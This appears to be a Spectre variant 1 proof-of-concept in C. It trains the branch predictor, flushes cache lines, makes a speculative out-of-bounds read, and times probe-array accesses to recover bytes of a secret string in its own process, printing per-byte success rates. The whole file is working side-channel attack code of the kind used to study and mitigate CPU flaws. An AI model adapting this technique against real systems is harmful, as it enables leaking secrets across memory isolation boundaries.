/*********************************************************************
*
* Spectre PoC
*
**********************************************************************/

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include "fcntl.h"
#include "sched.h"
#include "pthread.h"
#include "unistd.h"
#include "inttypes.h"

/********************************************************************
Victim code.
********************************************************************/
unsigned int array1_size = 16;
uint8_t unused1[64];
uint8_t array1[16] = {
  1,
  2,
  3,
  4,
  5,
  6,
  7,
  8,
  9,
  10,
  11,
  12,
  13,
  14,
  15,
  16
};
uint8_t unused2[64];
uint8_t array2[256 * 512]={0};

char * secret = "abcdefghijklmnopq.";

uint8_t temp = 0;



void victim_function(size_t x){
  if (x < array1_size) {
    temp &= array2[array1[x] * 512]; 
  }
}


static inline uint32_t rdtscp()
{
    uint32_t rv;
    asm volatile("rdtscp" : "=a"(rv)::"edx", "ecx");
    return rv;

}


static inline uint64_t rdtscp64()
{
    uint32_t low, high;
    asm volatile("rdtscp" : "=a" (low), "=d" (high) :: "ecx");
    return (((uint64_t)high) << 32) | low;
}


/********************************************************************
Analysis code
********************************************************************/


/*
 * the code for flushing an address from cache to memory
 * the input is a pointer
 */
static inline void flush(void* addr)
{
    asm volatile("clflush 0(%0)": : "r" (addr):);
}



/*
 * the code for loading an address and timing the load
 * the output of this function is the time in CPU cycles
 * the input is a pointer
 */
static inline uint32_t memaccesstime(void *v) {
  uint32_t rv;
  asm volatile("mfence\n"
               "lfence\n"
               "rdtscp\n"
               "mov %%eax, %%esi\n"
               "mov (%1), %%eax\n"
               "rdtscp\n"
               "sub %%esi, %%eax\n"
               : "=&a"(rv)
               : "r"(v)
               : "ecx", "edx", "esi");
  return rv;
}


int main()
{
  int trials = 100;
  int train_times = 750;
  int threshold = 150; 
  int busy_wait = 5000;

  for (size_t i = 0; i < sizeof(array2); i++) array2[i] = 1;

  int start = 46;
  int end = 114;
  int n = end - start;

  int *indices = malloc(n * sizeof(int));
  for (int j = 0; j < n; j++) indices[j] = start + j;

  srand((unsigned)rdtscp());

  size_t secret_len = 18;

  /* For each byte of secret */
  for (size_t i = 0; i < secret_len; i++) {
    unsigned char real_byte = (unsigned char)secret[i];
    int success_count = 0;

    size_t malicious_x = (size_t)((char*)&secret[i] - (char*)array1);

    for (int trial = 0; trial < trials; trial++) {

      for (int k = 0; k < 256; k++) {
        flush(&array2[k*512]);
        asm volatile("mfence\n\tlfence\n" ::: "memory");
      }

      for (volatile int z = 0; z < 50; z++) { }

      /* Train the branch predictor: many in-bounds calls immediately before the attack */
      for (int t = 0; t < train_times; t++) {
        victim_function((size_t)(t % array1_size));
      }
      /* These blocks cause spectre to work more reliably for some reason */
      victim_function(7); 
      victim_function(2); 
      victim_function(10);

      /* Ensure array1_size is flushed so CPU must re-load it (increasing chance of mispredict) */
      flush(&array1_size);
      asm volatile("mfence\n\tlfence\n" ::: "memory");

      /* small busy-wait to increase speculative window */
      for (volatile int z = 0; z < busy_wait; z++) { }

      /* The out-of-bounds speculative access */
      victim_function(malicious_x);

      /* Shuffle probe order with fisher-yates to defeat hardware prefetcher before probing */
      for (int j = n - 1; j > 0; j--) {
        int k = rand() % (j + 1);
        int tmp = indices[j];
        indices[j] = indices[k];
        indices[k] = tmp;
      }

      /* Probe: time accesses and pick the index with minimal access time */
      uint32_t best_time = UINT32_MAX;
      int best_val = -1;
      //int hitcounter = 0;
      for (int j = 0; j < n; j++) {
        int val = indices[j];
        uint8_t *addr = &array2[val * 512];
        uint32_t t = memaccesstime(addr);
        /*if(val == 'a'){
          printf("Time of a: %i", t);
        }*/
        if (t < best_time) {
          //hitcounter++;
          best_time = t;
          best_val = val;
          //printf("Time: %i %c", t, best_val);
        }
      }
      //printf("Hit counter: %i\n", hitcounter);

      /* Consider it a guess only if best_time looks like a cache hit */
      int guessed = -1;
      if (best_time <= threshold) guessed = best_val;

      if (guessed == (int)real_byte) success_count++;
    } /* end trials for this secret byte */
    

    double success_rate = 100.0 * ((double)success_count / (double)trials);
    printf("Byte %2zu: real=0x%02x ('%c')  successes=%3d/%d  rate=%.1f%%\n",
           i, (unsigned)real_byte,
           (real_byte >= 32 && real_byte <= 126) ? (char)real_byte : '?',
           success_count, trials, success_rate);
  }

  return 0;
}

